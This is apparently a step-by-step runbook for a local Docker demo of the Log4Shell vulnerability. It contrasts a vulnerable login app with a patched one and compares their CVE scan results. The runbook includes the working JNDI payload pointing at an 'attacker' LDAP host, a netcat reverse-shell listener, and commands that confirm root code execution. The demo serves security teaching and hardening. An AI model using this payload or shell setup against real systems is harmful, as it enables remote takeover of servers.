# Commands — step by step

Every command for the full live demo, in order. Mirrors the README runbook.
Run all of these from the repo root. You need **two terminals**: **A** (shell
catcher) and **B** (everything else).

Prereqs once: Docker Desktop (with `docker compose`) and a scanner —
`brew install grype` (or trivy). First build needs Internet; after that it runs offline.

---

## 0. Build & start all three containers — Terminal B
```bash
docker compose up -d --build
docker compose ps            # confirm vulnerable-app, hardened-app, attacker are Up
```
Open <http://localhost:8080> to show the plain login page.

## 1. Start the shell catcher — Terminal A
```bash
docker compose exec attacker nc -lvnp 4444
```
(Leave this blocking/waiting.)

## 2. Fire the exploit at the VULNERABLE app — Terminal B
```bash
./scripts/exploit.sh
```
Sends `${jndi:ldap://attacker:1389/Exploit}` in the username field and User-Agent.

## 3a. Interactive shell lands — Terminal A
A `#`/`$` prompt appears **inside the victim container**. Type:
```sh
id
hostname
cat /etc/os-release
exit
```

## 3b. Backup proof of RCE (always works) — Terminal B
```bash
docker compose exec vulnerable-app cat /tmp/pwned
# PWNED via Log4Shell (CVE-2021-44228) on <host> as uid=0(root) ...
```

## 4. Scan both images — Terminal B
```bash
./scripts/scan.sh
```
Reads out, e.g.:
```
>> Critical + High CVEs:   103  ->  0
>> Total known CVEs:       408  ->  8
```
Point at **CVE-2021-44228 (Critical)** in the `login-demo:vulnerable` table
(shown in plaintext because scan.sh passes `--by-cve`).

## 5. Scan just the hardened image (optional close-up) — Terminal B
```bash
grype login-demo:hardened --by-cve
# 0 critical, 0 high
```

## 6. Same attack on the HARDENED app → nothing happens — Terminal B
```bash
./scripts/exploit.sh http://localhost:8081
```
Terminal A gets **no new shell**. Confirm no proof file:
```bash
docker compose exec hardened-app ls /tmp/pwned    # No such file or directory
```

## 7. Tear down — Terminal B
```bash
docker compose down
```

---

## One-paste cheat sheet (non-interactive proof only)
```bash
docker compose up -d --build
./scripts/exploit.sh
docker compose exec vulnerable-app cat /tmp/pwned          # RCE proof
./scripts/scan.sh                                          # 408/103 vs 8/0
./scripts/exploit.sh http://localhost:8081                 # hardened: attack fails
docker compose exec hardened-app ls /tmp/pwned || echo "hardened: not exploited"
docker compose down
```

## Reset between runs
```bash
docker compose down && docker compose up -d --build
```
